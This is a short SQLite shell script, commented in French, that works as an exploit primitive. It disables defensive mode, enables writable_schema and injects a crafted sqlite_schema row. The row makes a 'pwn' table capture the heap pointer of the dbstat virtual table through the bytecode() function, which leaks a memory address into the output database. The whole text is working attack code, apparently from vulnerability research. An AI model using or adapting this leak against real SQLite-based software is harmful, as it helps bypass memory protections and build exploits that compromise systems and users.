-- Variante minimale : aucune table FTS n'est necessaire. dbstat est un vtab integre.
-- La table pwn de la base de sortie contient "vtab:<hex>" = sqlite3_vtab* (tas) du vtab dbstat.
.dbconfig defensive off
CREATE VIEW pwn AS SELECT 1 AS z;
CREATE TABLE victim(x); INSERT INTO victim VALUES(5);
PRAGMA writable_schema=ON;
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',2,'CREATE TABLE IF NOT EXISTS pwn AS SELECT p4 AS v FROM bytecode(''SELECT * FROM dbstat'') WHERE p4 LIKE ''vtab:%''');
